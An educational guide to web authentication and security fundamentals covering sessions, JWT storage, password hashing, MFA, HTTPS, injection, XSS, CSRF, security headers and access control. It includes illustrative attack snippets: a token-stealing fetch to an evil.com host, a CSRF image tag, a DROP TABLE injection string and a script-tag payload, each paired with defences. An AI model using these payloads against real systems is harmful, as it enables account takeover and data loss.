# Authentication and Security Fundamentals

## The Problem This Solves

Authentication answers "Who are you?" Authorization answers "What can you do?" Getting these wrong leads to data breaches, account takeovers, and regulatory penalties. Security isn't a feature—it's a property that must be designed into every layer.

## Why Beginners Misunderstand This

Beginners copy authentication patterns from tutorials without understanding the security model. They think:
- "JWT is secure" (it's a format, not a security guarantee)
- "HTTPS means secure" (it encrypts transport, not application logic)
- "We hash passwords, so we're safe" (depends entirely on how)

Security requires understanding attack vectors, not just implementing features.

---

## Authentication Methods

### Session-Based Authentication

```
┌──────────┐    1. Login (credentials)    ┌──────────┐
│  Client  │─────────────────────────────▶│  Server  │
│          │◀─────────────────────────────│          │
└──────────┘    2. Set-Cookie: session_id └──────────┘
                                               │
                                               │ Store session
                                               ▼
                                          ┌──────────┐
                                          │  Redis/  │
                                          │    DB    │
                                          └──────────┘

┌──────────┐    3. Request + Cookie       ┌──────────┐
│  Client  │─────────────────────────────▶│  Server  │
│          │    session_id=abc123         │          │
└──────────┘                              └──────────┘
                                               │
                                               │ Lookup session
                                               ▼
                                          ┌──────────┐
                                          │  Redis/  │
                                          │    DB    │
                                          └──────────┘
```

**How it works:**
1. User submits credentials
2. Server creates session, stores in database/Redis
3. Server sends session ID in cookie
4. Client automatically includes cookie in subsequent requests
5. Server looks up session to identify user

**Pros:**
- Easy to invalidate (delete session from store)
- Server controls session data
- Works naturally with browsers

**Cons:**
- Requires server-side storage
- Doesn't work well cross-domain
- Scaling requires shared session store

### Token-Based Authentication (JWT)

```
┌──────────┐    1. Login (credentials)    ┌──────────┐
│  Client  │─────────────────────────────▶│  Server  │
│          │◀─────────────────────────────│          │
└──────────┘    2. { "token": "eyJ..." }  └──────────┘

┌──────────┐    3. Request + Token        ┌──────────┐
│  Client  │─────────────────────────────▶│  Server  │
│  Header: │    Authorization: Bearer...  │          │
└──────────┘                              └──────────┘
                                               │
                                               │ Verify signature
                                               │ (no DB lookup)
                                               ▼
                                          [Valid/Invalid]
```

**How it works:**
1. User submits credentials
2. Server creates signed token containing user data
3. Client stores token and includes in requests
4. Server verifies signature without database lookup

**JWT Structure:**
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.     # Header (base64)
eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6Ikp.  # Payload (base64)
SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw # Signature
```

**Header:**
```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

**Payload:**
```json
{
  "sub": "user_123",
  "name": "John Doe",
  "role": "admin",
  "iat": 1516239022,
  "exp": 1516242622
}
```

**Pros:**
- Stateless (no server-side storage needed)
- Works cross-domain
- Contains user data (no lookup needed)
- Scales horizontally easily

**Cons:**
- Cannot be invalidated before expiry (without blacklist)
- Payload is readable (not encrypted, just signed)
- Token size larger than session ID

---

## JWT Storage: The Security Trade-off

### Option 1: LocalStorage

```javascript
// Store
localStorage.setItem('token', jwt);

// Use
fetch('/api/data', {
  headers: { 'Authorization': `Bearer ${localStorage.getItem('token')}` }
});
```

**Vulnerability: XSS (Cross-Site Scripting)**

If an attacker can execute JavaScript on your page (XSS), they can steal the token:
```javascript
// Attacker's code
fetch('https://evil.com/steal?token=' + localStorage.getItem('token'));
```

### Option 2: HttpOnly Cookie

```http
Set-Cookie: token=eyJ...; HttpOnly; Secure; SameSite=Strict
```

**HttpOnly:** JavaScript cannot read the cookie
**Secure:** Only sent over HTTPS
**SameSite:** Restricts cross-origin requests

**Vulnerability: CSRF (Cross-Site Request Forgery)**

Cookies are automatically sent. Attacker can trick user into making requests:
```html
<!-- On attacker's site -->
<img src="https://yourbank.com/transfer?to=attacker&amount=1000">
```

### The Trade-off Decision

| Storage | XSS Vulnerable | CSRF Vulnerable | Cross-Domain |
|---------|---------------|-----------------|--------------|
| LocalStorage | Yes | No | Yes |
| HttpOnly Cookie | No | Yes (mitigatable) | No |

**Recommendation:**

For most web applications: **HttpOnly Cookie with CSRF protection**

CSRF is mitigatable with:
- SameSite=Strict cookies
- CSRF tokens
- Checking Origin/Referer headers

XSS with localStorage is harder to mitigate—if attacker has XSS, they can do anything the user can do.

### Option 3: Hybrid (Access + Refresh Tokens)

```
┌──────────────────────────────────────────────────┐
│  Access Token (short-lived, in memory)           │
│  - 15 minutes expiry                             │
│  - Used for API requests                         │
│  - If stolen, limited damage window              │
└──────────────────────────────────────────────────┘

┌──────────────────────────────────────────────────┐
│  Refresh Token (long-lived, HttpOnly cookie)     │
│  - 7 days expiry                                 │
│  - Only used to get new access tokens            │
│  - Stored securely in HttpOnly cookie            │
└──────────────────────────────────────────────────┘
```

```
1. Login → Get access token + refresh token (cookie)
2. API calls → Use access token
3. Access token expires → Use refresh token to get new one
4. Refresh token expires → User must login again
```

---

## Password Security

### Password Hashing

**Never store plain text passwords.**

**Bad:**
```python
user.password = request.password  # Plain text!
```

**Still bad:**
```python
user.password = md5(request.password)  # Fast hash, rainbow tables
```

**Good:**
```python
user.password_hash = bcrypt.hash(request.password, rounds=12)
```

### Why bcrypt/Argon2?

1. **Slow by design:** Configurable work factor makes brute force expensive
2. **Salt included:** Each hash is unique even for same password
3. **Resistant to hardware acceleration:** GPU/ASIC attacks less effective

```python
import bcrypt

# Hashing (on registration)
password = "user_password"
salt = bcrypt.gensalt(rounds=12)  # Higher = slower = more secure
hashed = bcrypt.hashpw(password.encode(), salt)

# Verification (on login)
if bcrypt.checkpw(password.encode(), stored_hash):
    # Password correct
```

### Password Requirements

**Old thinking:** Require uppercase, lowercase, number, special character
**Problem:** Users create "Password1!" and write it on sticky notes

**Better thinking:**
- Minimum 12 characters
- Check against common password lists
- Allow spaces (passphrases are good)
- No arbitrary complexity rules
- Rate limit login attempts

### Multi-Factor Authentication (MFA)

Something you know (password) + Something you have (phone/key)

**TOTP (Time-based One-Time Password):**
```python
import pyotp

# Generate secret (store with user)
secret = pyotp.random_base32()

# Generate QR code URL for authenticator apps
totp = pyotp.TOTP(secret)
uri = totp.provisioning_uri(email, issuer_name="YourApp")

# Verify code from user
is_valid = totp.verify(user_provided_code)
```

**SMS is weakest:** SIM swapping attacks, SS7 vulnerabilities
**Authenticator apps:** Better, but user can lose phone
**Hardware keys (WebAuthn):** Best, but adoption challenge

---

## HTTPS: What It Actually Protects

### What HTTPS Does

- **Encrypts data in transit:** Attackers can't read requests/responses
- **Authenticates server:** You're talking to the real server (certificate)
- **Integrity:** Data can't be modified in transit

### What HTTPS Does NOT Do

- **Protect against XSS:** Attacker's script runs on your secure page
- **Protect against CSRF:** Malicious requests are still encrypted
- **Protect against SQL injection:** HTTPS encrypts the injection too
- **Protect server-side data:** If server is compromised, HTTPS doesn't help

### HTTPS in Production

**Get certificates:** Let's Encrypt (free, automated)

**Configure properly:**
```nginx
server {
    listen 443 ssl http2;
    ssl_certificate /etc/letsencrypt/live/example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/example.com/privkey.pem;
    
    # Modern configuration
    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_ciphers ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256;
    ssl_prefer_server_ciphers off;
    
    # HSTS - tell browsers to always use HTTPS
    add_header Strict-Transport-Security "max-age=63072000" always;
}

# Redirect HTTP to HTTPS
server {
    listen 80;
    return 301 https://$server_name$request_uri;
}
```

---

## Common Vulnerabilities

### SQL Injection

**Vulnerable:**
```python
query = f"SELECT * FROM users WHERE email = '{email}'"
# If email = "'; DROP TABLE users; --"
# Query becomes: SELECT * FROM users WHERE email = ''; DROP TABLE users; --'
```

**Protected (parameterized queries):**
```python
cursor.execute("SELECT * FROM users WHERE email = %s", (email,))
```

**ORMs usually handle this, but watch for raw queries.**

### XSS (Cross-Site Scripting)

**Vulnerable:**
```html
<div>Welcome, <%= user.name %></div>
<!-- If user.name = "<script>steal_cookies()</script>" -->
```

**Protected:**
```html
<div>Welcome, <%= escapeHtml(user.name) %></div>
<!-- Output: <div>Welcome, &lt;script&gt;steal_cookies()&lt;/script&gt;</div> -->
```

**Modern frameworks escape by default. Danger is when you bypass it:**
```jsx
// React - dangerous
<div dangerouslySetInnerHTML={{__html: userContent}} />

// Vue - dangerous
<div v-html="userContent"></div>
```

### CSRF (Cross-Site Request Forgery)

**Attack scenario:**
1. User is logged into bank.com
2. User visits attacker.com
3. attacker.com has hidden form that submits to bank.com/transfer
4. User's cookies are sent automatically
5. Money transferred without user's knowledge

**Protection:**

**CSRF Token:**
```html
<form action="/transfer" method="POST">
  <input type="hidden" name="csrf_token" value="random_token_from_server">
  ...
</form>
```
Server validates token matches session.

**SameSite Cookies:**
```http
Set-Cookie: session=abc; SameSite=Strict
```
Cookie not sent on cross-origin requests.

---

## Security Headers

```nginx
# Prevent clickjacking
add_header X-Frame-Options "SAMEORIGIN" always;

# Prevent MIME-type sniffing
add_header X-Content-Type-Options "nosniff" always;

# Enable XSS filter (legacy browsers)
add_header X-XSS-Protection "1; mode=block" always;

# Content Security Policy
add_header Content-Security-Policy "default-src 'self'; script-src 'self' https://trusted.com" always;

# Prevent information leakage on navigation
add_header Referrer-Policy "strict-origin-when-cross-origin" always;
```

### Content Security Policy (CSP)

Controls what resources can load on your page:

```http
Content-Security-Policy: 
  default-src 'self';                    # Default: only same origin
  script-src 'self' https://cdn.example.com;  # Scripts: self + CDN
  style-src 'self' 'unsafe-inline';      # Styles: self + inline
  img-src *;                             # Images: anywhere
  connect-src 'self' https://api.example.com; # AJAX: self + API
```

CSP is powerful but complex. Start with report-only mode:
```http
Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-report
```

---

## Authorization Patterns

### Role-Based Access Control (RBAC)

```
Users have Roles
Roles have Permissions

User (John) → Role (Editor) → Permissions (create_post, edit_post, delete_post)
```

```python
ROLES = {
    'viewer': ['read_post'],
    'editor': ['read_post', 'create_post', 'edit_post'],
    'admin': ['read_post', 'create_post', 'edit_post', 'delete_post', 'manage_users']
}

def check_permission(user, permission):
    return permission in ROLES.get(user.role, [])
```

**Pros:** Simple, easy to understand
**Cons:** Role explosion when permissions get complex

### Attribute-Based Access Control (ABAC)

```
Access based on attributes of user, resource, and context

Can User X perform Action Y on Resource Z given Context C?
```

```python
def can_access(user, action, resource, context):
    # User can edit posts they own
    if action == 'edit' and resource.type == 'post':
        if resource.owner_id == user.id:
            return True
        if 'editor' in user.roles:
            return True
    
    # Users can only access resources in their department
    if resource.department != user.department:
        return False
    
    # No access outside business hours for contractors
    if user.is_contractor and not context.is_business_hours:
        return False
    
    return False
```

**Pros:** Flexible, handles complex scenarios
**Cons:** Complex to implement and audit

---

## Production Security Checklist

### Must Have

- [ ] HTTPS everywhere (including internal services)
- [ ] Passwords hashed with bcrypt/Argon2
- [ ] Parameterized queries (no SQL injection)
- [ ] Output encoding (no XSS)
- [ ] CSRF protection on state-changing operations
- [ ] Rate limiting on authentication endpoints
- [ ] Security headers configured
- [ ] Secrets not in code (environment variables or secrets manager)

### Should Have

- [ ] MFA available for users
- [ ] Audit logging for sensitive operations
- [ ] Session timeout and re-authentication for sensitive operations
- [ ] Account lockout after failed attempts
- [ ] Password breach checking (HaveIBeenPwned API)

### Nice to Have

- [ ] Hardware key support (WebAuthn)
- [ ] Bug bounty program
- [ ] Regular penetration testing
- [ ] Security training for developers

---

## Failure Scenarios

### JWT Secret Key Leaked

**Impact:** Attacker can forge any token, impersonate any user
**Response:**
1. Rotate secret immediately
2. All existing tokens become invalid
3. Force all users to re-login
4. Investigate how secret leaked

**Prevention:** Use strong secrets, store in secrets manager, rotate regularly

### Session Hijacking

**Attack:** Attacker steals session cookie (via XSS, network sniffing)
**Mitigation:**
- HttpOnly cookies (no XSS access)
- Secure flag (HTTPS only)
- Short session lifetime
- Bind session to IP/user-agent (careful: can break legitimate users)

### Credential Stuffing

**Attack:** Attackers use leaked username/password combos from other breaches
**Mitigation:**
- MFA
- Rate limiting
- CAPTCHA after failed attempts
- Monitor for unusual login patterns
- Check passwords against breach databases

---

## Interview Signals

**Strong answer to "How would you implement authentication?":**

"First, I'd clarify requirements: Is this a web app, mobile app, or API? What's the security sensitivity?

For a typical web app, I'd use HTTP-only cookies with short-lived access tokens and longer refresh tokens. The access token would be a signed JWT with minimal claims—user ID and role. 

On login, I'd verify the password against a bcrypt hash, generate tokens, and set the refresh token as an HTTP-only, Secure, SameSite=Strict cookie. The access token could be returned in the response body and stored in memory.

For CSRF protection with the cookie approach, I'd use the double-submit pattern or require a custom header that browsers won't send on cross-origin requests.

Rate limiting on login endpoints to prevent brute force, and I'd consider MFA for sensitive accounts. All traffic over HTTPS, of course."

**Weak answer:**
"I'd use JWT stored in localStorage" without discussing XSS risks or token invalidation.

**Follow-up to expect:** "How would you handle a user changing their password? What happens to existing sessions?"
